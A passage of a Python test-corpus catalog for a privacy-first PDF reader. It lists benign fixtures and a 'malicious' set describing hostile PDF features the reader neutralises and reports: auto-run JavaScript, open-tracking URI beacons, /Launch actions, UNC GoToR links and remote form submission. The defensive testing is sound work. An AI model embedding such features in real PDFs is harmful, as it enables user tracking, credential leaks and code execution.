    pages: int | None = None
    findings: list[str] = field(default_factory=list)
    text: list[str] = field(default_factory=list)


SAMPLES = [
    # benign
    Sample("benign/single-page.pdf", benign_single_page, "Smallest valid document.",
           "Opens; one Letter page.", 1, text=["Hello, PDF Reader."]),
    Sample("benign/multi-page-10.pdf", benign_multi_page, "Ten pages; a unique keyword on page 7.",
           "Opens; 10 pages; searching 'needle' finds exactly one hit on page 7.", 10,
           text=["Page 1 of 10", "needle"]),
    Sample("benign/page-labels-styles.pdf", benign_page_labels_styles,
           "Ten pages with /PageLabels: roman (i..iv), decimal (1..4), prefixed (A-1..A-2).",
           "Opens; 10 pages; displays custom page labels in page box and thumbnails.", 10,
           text=["Page 1 of 10", "Page 4 of 10"]),
    Sample("benign/mixed-text-zh-en.pdf", benign_mixed_text,
           "English and Traditional Chinese text (Type0 font, non-embedded, with ToUnicode).",
           "Opens; both strings are drawn and searchable. The worker substitutes its bundled Droid CJK font for the "
           "non-embedded CNS1 font (DEC-03); without a CJK font MuPDF cannot load the font and the Chinese line is "
           "neither drawn nor searchable.",
           1, text=["Privacy-first PDF Reader", CJK_TEXT]),
    Sample("benign/outline-3-levels.pdf", benign_outline, "Three-level outline over six pages.",
           "Outline shows Chapter 1 > Section 1.1 > Subsection 1.1.1, Chapter 2 > Section 2.1, Appendix; each jumps to its page.",
           6),
    Sample("benign/internal-links.pdf", benign_internal_links, "Internal links (Dest and GoTo action).",
           "Clicking the links on page 1 navigates to pages 3 and 2 without any dialog.", 3),
    Sample("benign/external-https-link.pdf", benign_external_link, "One external https link.",
           "Clicking shows a confirmation dialog with the full URL; cancelling does nothing.", 1),
    Sample("benign/rotated-page.pdf", benign_rotated, "Second page has /Rotate 90.",
           "Page 2 is displayed rotated 90 degrees clockwise.", 2),
    Sample("benign/mixed-page-sizes.pdf", benign_page_sizes, "A4, Letter, A3 landscape and a 200 x 200 pt page.",
           "Each page keeps its own size.", 4),
    Sample("benign/image-only.pdf", benign_image_only, "A page with an image and no text layer.",
           "Renders a gradient; search reports that the document has no text layer.", 1),
    Sample("benign/jpx-image.pdf", benign_jpx_image, "A page with a JPEG 2000 image (/JPXDecode).",
           "Renders the image; search reports that the document has no text layer.", 1),
    Sample("benign/scanned-text.pdf", benign_scanned_text,
           "A scan: the page is one picture of two lines of text (PRIVACY FIRST, SECRET PAPER) and nothing "
           "else, so it has no text layer.",
           "Search finds nothing and text cannot be selected until the text is recognised (OCR, B2-10); "
           "then both lines can be searched.", 1),
    Sample("benign/scanned-two-columns.pdf", benign_scanned_two_columns,
           "A scan in two columns under a title (FIFTY CITIES), two paragraphs of four lines in each column, "
           "with no text layer.",
           "Once recognised (OCR, B2-10), the Markdown export (ADR 0040, #855) writes the title as a heading, "
           "then the left column's two paragraphs, then the right column's.", 1),
    Sample("benign/scanned-skew-2.pdf", benign_scanned_skew_2,
           "A scan: two lines of text (PRIVACY FIRST, SECRET PAPER) skewed by 2 degrees clockwise.",
           "Deskewed and recognised by OCR (B6-11).", 1),
    Sample("benign/scanned-skew-5.pdf", benign_scanned_skew_5,
           "A scan: two lines of text (PRIVACY FIRST, SECRET PAPER) skewed by 5 degrees clockwise.",
           "Deskewed and recognised by OCR (B6-11).", 1),
    Sample("benign/scanned-skew-10.pdf", benign_scanned_skew_10,
           "A scan: two lines of text (PRIVACY FIRST, SECRET PAPER) skewed by 10 degrees clockwise.",
           "Deskewed and recognised by OCR (B6-11).", 1),
    Sample("benign/scanned-noisy.pdf", benign_scanned_noisy,
           "A scan: two lines of text (PRIVACY FIRST, SECRET PAPER) with isolated noise dots.",
           "Denoised and recognised by OCR (B6-11).", 1),
    Sample("benign/scanned-text-layer-jpeg.pdf", benign_scanned_text_layer_jpeg,
           "A beige-paper JPEG scan (8x8 dark text blocks) with an aligned 3 Tr invisible text layer (#751).",
           "Edit Text lists both lines as scanned lines and replaces one in place on the beige paper.", 1,
           text=SCANNED_LAYER_JPEG_LINES),
    Sample("benign/scanned-text-layer-1bit.pdf", benign_scanned_text_layer_1bit,
           "A 1-bit Flate monochrome scan with an aligned 3 Tr invisible text layer (#751).",
           "Edit Text lists both lines as scanned lines and replaces one in place without altering outside pixels.", 1,
           text=SCANNED_LINES),
    Sample("benign/encrypted-rc4-40.pdf", benign_encrypted,
           "Encrypted with the standard handler (RC4 40-bit, R2); user password 'user', owner password 'owner'.",
           "Asks for a password (MVP-16): 'user' or 'owner' opens it, any other is refused.", 1),
    Sample("benign/encrypted-aes256.pdf", benign_encrypted_aes256,
           "AES-256 encryption (standard security handler, revision 6); user password 'user', owner 'owner'.",
           "Asks for a password (MVP-16): 'user' or 'owner' opens it, any other is refused; once open, "
           "the text is readable.", 1),
    Sample("benign/restricted-no-copy-no-print.pdf", benign_restricted_no_copy,
           "AES-256 (R6) with an empty user password and owner password 'owner'; /P forbids copying and printing.",
           "Opens without a password (MVP-19): text can be selected but not copied, and the document cannot be "
           "printed.", 1, text=[NO_COPY_TEXT]),
    Sample("benign/restricted-no-modify.pdf", benign_restricted_no_modify,
           "AES-256 (R6) with an empty user password and owner password 'owner'; /P forbids changing the "
           "document (bit 4).",
           "Opens without a password (B2-22): the redaction tool is disabled and the redaction panel says the "
           "author does not allow changes.", 1, text=[NO_MODIFY_TEXT]),
    Sample("benign/restricted-low-res-print.pdf", benign_restricted_low_res_print,
           "AES-256 (R6) with an empty user password and owner password 'owner'; /P allows printing but not at "
           "high quality.",
           "Opens without a password (MVP-19): copying works; printing is at low resolution only.", 1,
           text=[LOW_RES_TEXT]),
    Sample("benign/restricted-open-password.pdf", benign_restricted_open_password,
           "AES-256 (R6); user password 'user', owner password 'owner'; /P forbids copying and printing.",
           "Asks for a password: with 'user' the text cannot be copied and the document cannot be printed; with "
           "'owner' nothing is restricted, as in Acrobat (#88).", 1),
    Sample("benign/metadata-full.pdf", benign_metadata_full,
           f"Every kind of metadata the privacy export removes, each naming '{PRIVATE_AUTHOR}': /Info, XMP on the "
           "catalog, the page and an image (with a GPS position), /PieceInfo, a page thumbnail, /LastModified, and "
           "a sticky note's author and dates.",
           "Opens like an ordinary document (B2-03). Its privacy export has none of these, a new /ID, and renders "
           f"the same; the bytes '{PRIVATE_AUTHOR}' appear nowhere in it.", 1, text=[METADATA_TEXT]),
    Sample("benign/photo-exif.pdf", benign_photo_exif,
           "A page with a photograph stored as the JPEG it is (/DCTDecode), carrying what a camera and the programs "
           f"after it wrote: EXIF with the camera '{PRIVATE_MODEL}', the time '{PRIVATE_TIME}' and a GPS position, XMP "
           f"and IPTC naming '{PRIVATE_AUTHOR_NAME}', a comment, a JFIF thumbnail, a Multi-Picture index and a second "
           "picture after the end of the first; the picture's dictionary has XMP of its own.",
           "Opens like an ordinary document. The batch's copy without EXIF (B3-04) draws the same page and has none "
           f"of '{PRIVATE_MAKE}', '{PRIVATE_TIME}', '{PRIVATE_AUTHOR_NAME}', 'Exif' or the thumbnail.", 1,
           text=[PHOTO_TEXT]),
    Sample("benign/form-fields.pdf", benign_form_fields,
           "One page with a text field with a value, a multi-line one, one with a 5-character limit, a read-only "
           "and a required one, a check box, a radio group of three, a combo box and a list box; no script.",
           "Opens; 1 page; the fields can be filled in, saved, and flattened (B2-09).", 1,
           text=["Form with every kind of field"]),
    Sample("benign/form-calculation.pdf", benign_form_calculation,
           "One page with two number fields (AFNumber_Keystroke, AFNumber_Format) and a read-only total "
           "(AFSimple_Calculate SUM, AFNumber_Format) in the calculation order (#238, ADR 0021).",
           "No script runs on opening; findings reported; once the user enables them, 12.5 and 30 make 42.50.", 1,
           ["javaScript", "additionalActions"],
           text=["Form with a calculated total"]),
    Sample("benign/form-calculation-total-only.pdf", benign_form_calculation_total_only,
           "As form-calculation.pdf, but only the total has scripts: the two number fields have none (#238).",
           "No script runs on opening; findings reported; once enabled, filling in either number changes the total.", 1,
           ["javaScript", "additionalActions"],
           text=["Form where only the total has a script"]),
    Sample("benign/form-detection.pdf", benign_form_detection,
           "A printed form without fields: lines after labels, one line below two Chinese labels, a box, check "
           "boxes, boxes of single digits, a table, a tall box and a row of underscores; the same on a page with "
           "/Rotate 90; a page with one field already; a page of plain text with rules and a full table.",
           "Opens; 4 pages. Looking for form fields (B9-09, #929) suggests 13 on page one, 3 on page two, only "
           "the line without a field on page three, and nothing on page four.", 4,
           text=["Application form", "姓名", "Page two is turned"]),
    Sample("malformed/form-detection-grid.pdf", malformed_form_detection_grid,
           "Page one is a grid of 5,400 lines; page two has a label and a line.",
           "Opens; 2 pages. Looking for form fields says that page one is too complex, and suggests one field on "
           "page two (B9-09, #929).", 2, text=["Name:"]),
    Sample("benign/form-data-export.pdf", benign_form_data_export,
           "One page with text, multi-line, check boxes (including special-character state name), radio group, "
           "combo box, list box, CJK and special-character dotted hierarchical names, plus excluded password, "
           "hidden, NoView, push-button, and blank signature fields (B9-05, #905, ADR 0042).",
           "Opens; 1 page; exporting form data emits only the 10 listed non-password fields in FDF/XFDF/XML/CSV.", 1,
           text=["Form data export sample"]),
    Sample("benign/tagged-form-two-pages.pdf", benign_tagged_form,
           "Two tagged pages (a paragraph, then a figure with alt text), each with a filled text field.",
           f"Opens; 2 pages. Once page two is deleted and the document saved, the file has neither "
           f"'{TAGGED_ALT_TEXT}' nor '{TAGGED_PAGE_TWO_VALUE}' (#138), and still has page one's paragraph and "
           f"field.", 2, text=["Tagged page one", "Tagged page two"]),
    Sample("benign/alt-text-shared-form.pdf", benign_alt_text_shared_form,
           f"Two tagged pages drawing the same Form XObject with inline /ActualText '{ALT_TEXT_SECRET}', "
           f"plus '{ALT_TEXT_SECRET}' in page one's visible text (ADR 0038, #803).",
           f"Opens; 2 pages. Redacting '{ALT_TEXT_SECRET}' on page one instances page one's copy of the form "
           f"without the secret while page two's untouched form keeps its inline /ActualText, so the post-save "
           f"check reports places=0 and alt_text_places>0.", 2,
           text=["Shared form page one", ALT_TEXT_SECRET, "Shared form page two"]),
    Sample("benign/alt-text-nested-forms.pdf", benign_alt_text_nested_forms,
           f"One tagged page drawing Form A (named /Properties /ActualText '{ALT_TEXT_SECRET}') which draws "
           f"Form B (inline BDC /Alt '{ALT_TEXT_SECRET}'), plus '{ALT_TEXT_SECRET}' in visible text (ADR 0038, #803).",
           f"Opens; 1 page. Redacting '{ALT_TEXT_SECRET}' removes visible text and both nested-form alt texts "
           f"so no stream or string retains '{ALT_TEXT_SECRET}' and the post-save check reports 0 / 0 / false.", 1,
           text=["Nested forms page one", ALT_TEXT_SECRET]),
    Sample("benign/alt-text-mixed.pdf", benign_alt_text_mixed,
           f"One tagged page combining inline BDC /ActualText, named /Properties /Alt, and StructElem /Alt "
           f"all carrying '{ALT_TEXT_SECRET}', plus '{ALT_TEXT_SECRET}' in visible text (ADR 0038, #803).",
           f"Opens; 1 page. Redacting '{ALT_TEXT_SECRET}' strips all three alt-text forms so no stream or "
           f"string retains '{ALT_TEXT_SECRET}' and the post-save check reports 0 / 0 / false.", 1,
           text=["Mixed alt text page one", ALT_TEXT_SECRET]),
    Sample("benign/signed.pdf", benign_signed,
           "Signed (adbe.pkcs7.detached, SHA-256, RSA-2048) with the corpus's self-signed test certificate. The "
           "key is derived from a fixed seed in generate.py, so anyone can re-create it: never trust it.",
           "Opens like an ordinary document; the signature field is readable. The MVP neither verifies nor "
           "shows signatures.", 1, text=[SIGNED_TEXT]),
    Sample("benign/signed-docmdp-p1.pdf", benign_signed_docmdp,
           "Certification signature with DocMDP P=1 (no changes allowed), same test certificate.",
           "Opens; the app must never write to it: a document identifier would break the certification "
           "(ADR 0010).", 1, text=[CERTIFIED_TEXT]),
    Sample("benign/perms-ur3.pdf", benign_perms_ur3,
           "Catalog already carries /Perms << /UR3 ... >> without /DocMDP or any signed signature field (B9-03).",
           "Opens; can be certified with DocMDP, which adds /DocMDP to /Perms while preserving /UR3.", 1,
           text=[PERMS_UR3_TEXT]),
    Sample("benign/signature-field-unsigned.pdf", benign_signature_field_unsigned,
           "One page with one visible empty signature field 'ApplicantSig' (#902).",
           "Opens; signing lists 'ApplicantSig' on page 1 as usable and signs into it without adding Signature1.",
           1, text=["Empty signature field sample"]),
    Sample("benign/signature-fields-two-pages.pdf", benign_signature_fields_two_pages,
           "Two pages with one visible empty signature field on each page ('Page1Sig', 'Page2Sig', #902).",
           "Opens; signing lists both fields ordered by page and defaults to 'Page1Sig'.",
           2, text=["Two-page signature form - Page 1", "Two-page signature form - Page 2"]),
    Sample("benign/signature-field-hidden.pdf", benign_signature_field_hidden,
           "One page with a hidden empty signature field 'HiddenSig' (/F 2, #902).",
           "Opens; signing lists 'HiddenSig' as invisible and signs it without an appearance stream.",
           1, text=["Hidden signature field sample"]),
    Sample("benign/signature-field-locked.pdf", benign_signature_field_locked,
           "One page with an empty signature field 'LockedSig' carrying /Lock (FieldMDP, #902).",
           "Opens; signing lists 'LockedSig' as disabled with FieldLock and refuses to sign into it.",
           1, text=["Locked signature field sample"]),
    Sample("benign/signature-field-seed-value.pdf", benign_signature_field_seed_value,
           "One page with an empty signature field 'SeedValueSig' carrying /SV (seed value, #902).",
           "Opens; signing lists 'SeedValueSig' as disabled with SeedValue and refuses to sign into it.",
           1, text=["Seed value signature field sample"]),
    Sample("benign/signature-fields-one-signed-one-unsigned.pdf", benign_signature_fields_one_signed_one_unsigned,
           "One page with one already-signed field ('Signature1', test certificate) and one empty field "
           "('Countersignature', #902).",
           "Opens; 'Signature1' verifies as valid (untrusted) and signing lists only 'Countersignature'.",
           1, text=["One signed and one empty signature field"]),
    Sample("benign/redaction-sample.pdf", benign_redaction_sample,
           f"A page with '{REDACTION_SECRET}' in visible text, a sticky note, a text field, a link, a bookmark and the "
           "document title; an image and a vector rectangle reach into the area (ADR 0016, B2-22).",
           "Opens; 1 page; redacting the secret removes the line, note, field and link without the secret string remaining; "
           "the bookmark and title stay outside the redaction area.", 1,
           text=["Public line one", f"{REDACTION_SECRET} inside", "Public line two"]),
    Sample("benign/personal-data.pdf", benign_personal_data,
           "Synthetic personal data patterns (valid and invalid checksums, multi-line) for Issue #302.",
           "Opens; 1 page; 11 valid items found (3 IDs, the last wrapped over two lines; 2 mobile; 2 landline; "
           "1 email; 1 card; 2 business numbers); wrong check digits, lengths and the tail of a longer number are not.", 1,
           text=["Personal Data Redaction Test Document", "A123456789", "0912-345-678"]),
    Sample("benign/attachment-text.pdf", benign_attachment_text,
           "A document with a plain text attachment (/Names /EmbeddedFiles).",
           "Opens; attachment list shows 'sample.txt' (.txt); can be saved to disk.", 1,
           ["embeddedFile"]),
    Sample("benign/attachment-no-name.pdf", benign_attachment_no_name,
           "A document with an embedded file having empty /F and /UF names.",
           "Opens; attachment name falls back to '附件 1'; can be saved.", 1,
           ["embeddedFile"]),
    Sample("benign/contract-v1.pdf", benign_contract_v1,
           "Two-page contract version 1 for text comparison testing (B3-24, E9).",
           "Opens; 2 pages with standard contract clauses.", 2,
           text=["SERVICE AGREEMENT - VERSION 1", "Alpha Corp and Beta LLC"]),
    Sample("benign/contract-v2.pdf", benign_contract_v2,
           "Two-page contract version 2 with additions, deletions, modifications, and cross-page changes (B3-24, E9).",
           "Opens; 2 pages with updated contract clauses.", 2,
           text=["SERVICE AGREEMENT - VERSION 2", "Alpha Corp and Gamma Inc", "Clause 3A. Expenses"]),
    Sample("benign/compare-picture-a.pdf", benign_compare_picture_a,
           "One-page text-only document for visual comparison testing (#451).",
           "Opens; 1 page with title and paragraphs for visual difference detection.", 1,
           text=["VISUAL COMPARISON TEST DOCUMENT", "visual difference detection"]),
    Sample("benign/compare-picture-b.pdf", benign_compare_picture_b,
           "One-page document with text and an added image for visual comparison testing (#451).",
           "Opens; 1 page with title, paragraphs, and a 120x80 pt picture below text.", 1,
           text=["VISUAL COMPARISON TEST DOCUMENT", "visual difference detection"]),
    Sample("benign/compare-same-as-a.pdf", benign_compare_picture_a,
           "One-page document visually identical to compare-picture-a.pdf for visual comparison testing (#451).",
           "Opens; 1 page visually identical to compare-picture-a.pdf, reporting no differences.", 1,
           text=["VISUAL COMPARISON TEST DOCUMENT", "visual difference detection"]),
    Sample("benign/page-labels.pdf", benign_page_labels,
           "A document with flat /PageLabels (lowercase roman numerals i-ii, then decimal 1-2).",
           "Opens; 4 pages; page labels cover roman and decimal pages.", 4,
           text=["Page 1: roman i", "Page 2: roman ii", "Page 3: decimal 1", "Page 4: decimal 2"]),
    Sample("benign/text-render-modes.pdf", benign_text_render_modes,
           "One word in each of the text rendering modes 0 and 4 to 7, a text object that switches from mode 4 to "
           "7 to 5, and one word drawn twice in mode 0 (#628).",
           "Opens; every word is extracted once, and 'Twice' twice. MuPDF 1.28 without the build-time patch "
           "extracts the words drawn in modes 4 to 6 a second time from the clip.", 1,
           text=TEXT_RENDER_MODE_WORDS + ["Twice"]),
    Sample("benign/text-clip-mode-switch.pdf", benign_text_clip_mode_switch,
           "A text object that clips one word in text rendering mode 7 and draws the next in mode 0, then a "
           "blue fill of the page in the same q ... Q (#638).",
           "Opens; 'Hello World' is extracted once; the blue shows only through Hello's glyphs and World stays "
           "black. MuPDF 1.28 without the build-time patch drops the clip (the page turns blue) and Hello.", 1,
           text=["Clip, then draw", "Hello World"]),
    Sample("benign/text-clip-ligature.pdf", benign_text_clip_ligature,
           "The fi ligature in text rendering modes 0, 4 and 7, which the font's ToUnicode maps to the two "
           "characters f and i (#678).",
           "Opens; Office0, Office4 and Office7 are each extracted once. MuPDF 1.28 without the build-time "
           "patch extracts Offce7 for mode 7.", 1,
           text=["Ligatures that clip"] + TEXT_CLIP_LIGATURE_WORDS),
    Sample("benign/type3-decimal-glyph-names.pdf", benign_type3_decimal_glyph_names,
           "A Type 3 font without ToUnicode whose glyphs are named g32, g33, ... after their decimal character "
           "codes (#629).",
           "Opens; the text is 'Hello World 2026'. MuPDF 1.28 without the build-time patch reads the names as "
           "hexadecimal TrueType glyph indexes (the space comes out as 'O').", 1,
           text=[TYPE3_GLYPH_NAMES_TEXT]),
    Sample("benign/truetype-glyph-index-names.pdf", benign_truetype_glyph_index_names,
           "A non-embedded TrueType font whose /Differences name glyphs g0024, ...: four hexadecimal digits of "
           "the glyph index, as in old Ghostscript subsets (#629).",
           "Opens; the text is 'GLYPH INDEX'.", 1,
           text=[TRUETYPE_GLYPH_INDEX_TEXT]),
    Sample("benign/layers-hidden.pdf", benign_layers_hidden,
           "One page with visible text and a hidden layer turned off via /OCProperties /D /OFF (#703).",
           "Opens; the hidden layer's red square is not rendered on its own, and shows after inserting into another file.",
           1, text=["Document with a hidden layer."]),
    Sample("benign/layers-visible.pdf", benign_layers_visible,
           "One page with a layer visible by default containing a blue square (#703).",
           "Opens; renders the blue square.",
           1, text=["Document with a visible layer."]),
    Sample("benign/layers-base-off.pdf", benign_layers_base_off,
           "One page with a layer hidden via /OCProperties /D /BaseState /OFF (#703).",
           "Opens; the hidden layer's red square is not rendered on its own, and shows after inserting into another file.",
           1, text=["Document with BaseState OFF layer."]),
    Sample("benign/layers-intent-design.pdf", benign_layers_intent_design,
           "One page with a /Design intent layer hidden under /D /Intent /View (#703).",
           "Opens; the Design intent layer's red square is not rendered on its own.",
           1, text=["Document with Design intent layer."]),
    Sample("benign/layers-ocmd-ve.pdf", benign_layers_ocmd_ve,
           "One page with content hidden via an OCMD /VE visibility expression (#703).",
           "Opens; /OCProperties /OCGs lists the base layer (MuPDF does not evaluate /OCMD /VE so the red square renders in MuPDF while viewers supporting /VE hide it).",
           1, text=["Document with OCMD visibility expression layer."]),
    Sample("benign/layers-empty-ocgs.pdf", benign_layers_empty_ocgs,
           "One page with /OCProperties /OCGs as an empty array (#703).",
           "Opens; reported as having no layers.",
           1, text=["Document with empty OCGs array."]),
    Sample("benign/layers-panel.pdf", benign_layers_panel,
           "One page with visible, hidden, radio-group, locked, CJK, control-char, long, and unlisted hidden layers (#442).",
           "Opens with 3 default-hidden layers (1 unlisted); toggling updates rendering without modifying the file.",
           1, text=["Document with layers panel fixture.", "VisibleLayerText"]),
    Sample("benign/recognised-text-layer.pdf", benign_recognised_text_layer,
           "One page with 3 Tr invisible text plus same-box 0 Tr visible text, 7 Tr clip text, alpha-0 text, "
           "an overlapping link and a sticky note (#749).",
           "Opens; correcting the 3 Tr word leaves visible, clipped, alpha-0 text, link and note intact "
           "and keeps the page pixel-identical.",
           1, text=RECOGNISED_TEXT_LAYER_WORDS),
    Sample("benign/accessibility-pass.pdf", benign_accessibility_pass,
           "21-page tagged PDF with title, /DisplayDocTitle, /Lang, bookmarks, figure /Alt, table /TH, "
           "form field /TU, /Tabs /S, extractable text, and unrestricted permissions (#834).",
           "Opens; all ten read-only accessibility checks pass.",
           21, text=["Accessible PDF sample (all checks pass)"]),
    Sample("benign/accessibility-fail-restricted.pdf", benign_accessibility_fail,
           "21-page AES-256 PDF (no open password, /P bit 10 cleared) with /MarkInfo /Marked false, "
           "no title, no /Lang, scan page 2, /Figure without /Alt on page 3, no bookmarks, "
           "form field without /TU on page 1, wrong /Tabs on pages 1 and 3, and /Table without /TH on page 3 (#834).",
           "Opens without password; all ten read-only accessibility checks fail with exact counts and page numbers.",
           21, text=["Accessibility fail sample page 1", "Accessibility fail sample page 3"]),
    Sample("benign/annotation-replies.pdf", benign_annotation_replies,
           "Two-page PDF with 2-level annotation replies, author/date, bidi/long author and text, /RT /Group, "
           "review state (/State), dangling /IRT, cross-page /IRT, mutual /IRT cycle, and >64-level chain (#445).",
           "Opens; valid replies attach to their root parent and are hidden on the page; review states are hidden "
           "and omitted; group, dangling, cross-page, cyclic, and >64-depth notes stay standalone.",
           2, text=["Annotation replies sample page 1", "Annotation replies sample page 2"]),
    Sample("benign/docx-paragraphs.pdf", benign_docx_paragraphs,
           "One page with left, centered, right-aligned and justified paragraphs, left and first-line indents, "
           "paragraph spacing, and horizontal divider rules (ADR 0041, #877).",
           "Word export with keepLayout=true preserves alignment (w:jc), indents (w:ind), spacing (w:spacing), "
           "and divider rules (w:pBdr); keepLayout=false emits plain paragraphs.",
           1, text=["Annual Compliance Summary", "Centered Caption Line", "Dated: 2026-12-22"]),
    Sample("benign/docx-bordered-table.pdf", benign_docx_bordered_table,
           "Two pages with bordered tables: page 1 has shaded header, multi-line cell, right-aligned numbers and "
           "a 3-column merged total row (gridSpan); page 2 has a 2-row vertically merged APAC cell (vMerge) (ADR 0041, #877).",
           "Word export with keepLayout=true emits native w:tbl grids with w:shd, w:tcBorders, w:gridSpan and w:vMerge; "
           "keepLayout=false emits plain paragraphs with no w:tbl.",
           2, text=["Quarterly Expense Summary", "Total Approved Budget", "Regional Support Roster", "APAC"]),
    Sample("benign/docx-borderless-table.pdf", benign_docx_borderless_table,
           "One page with a 5x4 column-aligned server inventory table without drawn border lines (ADR 0041, #877).",
           "Word export with keepLayout=true emits a native borderless w:tbl; keepLayout=false emits plain paragraphs with no w:tbl.",
           1, text=["Server Inventory (No Borders)", "worker-01", "End of borderless table sample."]),
    Sample("benign/docx-two-column.pdf", benign_docx_two_column,
           "One page two-column article with full-width title, abstract, divider rules and conclusion (ADR 0041, #878).",
           "Word export with keepLayout=true emits continuous sections and w:cols w:num=2 with left column before right; keepLayout=false emits plain paragraphs.",
           1, text=["Two-Column Layout Evaluation Report", "1. Left Column Introduction", "2. Right Column Analysis", "Conclusion:"]),
    Sample("benign/docx-header-footer.pdf", benign_docx_header_footer,
           "Three pages with repeating header, footer, divider rules and 'Page N of 3' page numbers (ADR 0041, #878).",
           "Word export with keepLayout=true promotes repeating header/footer to header1.xml/footer1.xml with PAGE/NUMPAGES fields and strips them from body.",
           3, text=["Technical Specification Draft", "Section 1: Architecture Overview", "Page 3 of 3"]),
    Sample("benign/docx-header-footer-zh.pdf", benign_docx_header_footer_zh,
           "Five pages with Chinese repeating header and '第 N 頁，共 5 頁' footer for full, partial and reversed export tests (ADR 0041, #878).",
           "Word export with keepLayout=true promotes Chinese header/footer with PAGE/NUMPAGES on full export, uses w:pgNumType w:start with literal total on contiguous partial export, and keeps reversed export literal.",
           5, text=["隱私優先技術規格草案", "第 1 章節正文內容說明", "第 5 頁，共 5 頁"]),
    Sample("benign/docx-mixed-orientation.pdf", benign_docx_mixed_orientation,
           "Four pages mixing A4 portrait and Letter portrait (with running header and '- N -' footer), A3 landscape and rotated Letter landscape (without headers/footers) (ADR 0041, #878).",
           "Word export with keepLayout=true emits per-page paper sizes and landscape orientation, promotes header/footer on pages 1-2, and unlinks headers/footers on pages 3-4 with blank parts.",
           4, text=["Quarterly Architecture Review", "Page 1: A4 Portrait", "Page 3: A3 Landscape Diagram", "Page 4: Rotated Landscape Appendix"]),
    Sample("benign/docx-varying-header-numbers.pdf", benign_docx_varying_header_numbers,
           "Anti-example: three pages whose top/bottom zones carry per-page invoice numbers (1001..1003), dates and chapter numbers (ADR 0041, #878).",
           "Word export with keepLayout=true must never merge varying non-page numbers into headers/footers; every distinct number stays in body.",
           3, text=["Invoice 1001", "Invoice 1002", "Invoice 1003", "Chapter 3"]),
    Sample("benign/docx-distinct-headers.pdf", benign_docx_distinct_headers,
           "Anti-example: three pages with completely distinct top and bottom lines on every page (ADR 0041, #878).",
           "Word export with keepLayout=true must not promote non-repeating headers or footers; all lines stay in body.",
           3, text=["Department A - Operations", "Department B - Engineering", "Department C - Compliance"]),
    Sample("benign/docx-list.pdf", benign_docx_list,
           "One page with a bulleted list of three items (two of them wrap) and a numbered list of three steps (ADR 0041, #879).",
           "Word export with keepLayout=true emits native lists (w:numPr and word/numbering.xml) and no longer writes the bullets and numbers as text; keepLayout=false keeps them as text.",
           1, text=["Release Readiness Checklist", "Confirm pdf_worker runs", "Open the target PDF document", "Dated: 2026-12-25"]),
    Sample("benign/docx-not-a-list.pdf", benign_docx_not_a_list,
           "Anti-example: lines that start with a year, a decimal number, a number in running text, one dash, or numbers that do not go on from one another (ADR 0041, #879).",
           "Word export with keepLayout=true must not make a list of any of them; every number and dash stays text.",
           1, text=["2026. The year", "3.5 times", "1. The rest of the text", "7. The seventh point"]),
    Sample("benign/docx-picture-beside-text.pdf", benign_docx_picture_beside_text,
           "One page with a picture on the left, a paragraph on its right and a full-width paragraph below both (ADR 0041, #879).",
           "Word export with keepLayout=true floats the picture (wp:anchor with wp:wrapSquare) beside its paragraph and starts the next paragraph below it; keepLayout=false puts it in a paragraph of its own.",
           1, text=["Figure Beside Paragraph Layout", "floating anchor", "Below the figure-and-text row"]),
    Sample("benign/docx-vertical-zh.pdf", benign_docx_vertical_zh,
           "One page with a horizontal Chinese title and two columns of vertical Chinese writing, right to left (ADR 0041, #879).",
           "Word export with keepLayout=true writes three whole paragraphs: the title, then the right column and the left one in a cell of vertical text.",
           1, text=["中文直書一頁"]),
    Sample("benign/docx-vertical-pages-zh.pdf", benign_docx_vertical_pages_zh,
           "Four pages of vertical Chinese writing with page numbers: a letter over two pages with first-line indents and a signature at the foot, two rows of lines above one another, and lines beside a picture (#949).",
           "Word export with keepLayout=true writes the first two pages as sections of vertical writing (w:textDirection in w:sectPr) and the rows on the others as cells of vertical text; keepLayout=false writes horizontal paragraphs.",
           4, text=["上下兩排的直書", "圖片旁邊的直書"]),
    # malicious
    Sample("malicious/js-document-level.pdf", malicious_js_document, "Document-level JavaScript in the names tree.",
           "No script runs; finding reported.", 1, ["javaScript"]),
    Sample("malicious/openaction-js.pdf", malicious_openaction_js, "JavaScript in /OpenAction.",
           "No script runs on open; findings reported.", 1, ["javaScript", "openAction"]),
    Sample("malicious/openaction-uri.pdf", malicious_openaction_uri, "URI in /OpenAction (open-tracking beacon).",
           "Nothing is opened or fetched; finding reported.", 1, ["openAction"]),
    Sample("malicious/page-aa.pdf", malicious_page_aa, "Page open/close additional actions with JavaScript.",
           "No script runs when the page is shown or hidden; findings reported.", 1,
           ["javaScript", "additionalActions"]),
    Sample("malicious/form-script-runaway.pdf", malicious_form_script_runaway,
           "Form whose calculate script never ends (#238, ADR 0021).",
           "No script runs on opening; findings reported; enabling scripts is stopped after 2 seconds, the document "
           "opens again with the edits it had, and scripts stay off.", 1,
           ["javaScript", "additionalActions"]),
    Sample("malicious/field-aa.pdf", malicious_field_aa, "Form field keystroke/format scripts.",
           "No script runs on opening; once the user enables them they run on input only, and app.alert does nothing; "
           "findings reported.", 1, ["javaScript", "additionalActions"]),
    Sample("malicious/submitform.pdf", malicious_submitform, "Button submitting the form to a remote URL.",
           "Nothing is sent; finding reported.", 1, ["submitForm"]),
    Sample("malicious/importdata.pdf", malicious_importdata, "Button importing form data from a file.",
           "No file is read; finding reported.", 1, ["importData"]),
    Sample("malicious/launch.pdf", malicious_launch, "Link with a /Launch action (nonexistent program).",
           "No program starts; the link is shown as blocked; finding reported.", 1, ["launch"]),
    Sample("malicious/gotor-unc.pdf", malicious_gotor_unc, "GoToR to a UNC path.",
           "No SMB connection is attempted; link blocked; findings reported.", 1,
           ["remoteGoTo", "uncReference"]),
    Sample("malicious/gotor-localhost-host.pdf", malicious_gotor_localhost_host, "GoToR to file://localhost.example/... (host only starts with localhost, #611).", "No SMB connection is attempted; link blocked; findings reported.", 1, ["remoteGoTo", "uncReference"]),
    Sample("malicious/gotoe.pdf", malicious_gotoe, "GoToE into an embedded document.",
           "Link blocked; finding reported.", 1, ["embeddedGoTo"]),
    Sample("malicious/remote-filespec.pdf", malicious_remote_filespec,
           "Image XObject whose data is an external stream at a URL (remote resource beacon).",
           "Nothing is fetched; the image is not drawn; finding reported.", 1, ["remoteFileSpec"]),
    Sample("malicious/xfa.pdf", malicious_xfa, "XFA form with a remote submit event.",
           "XFA is ignored; finding reported.", 1, ["xfa"]),
    Sample("malicious/embedded-file.pdf", malicious_embedded_file, "Document with an embedded file.",
           "The attachment is never opened or extracted automatically; finding reported.", 1, ["embeddedFile"]),
    Sample("malicious/composite-sanitize.pdf", malicious_composite_sanitize,
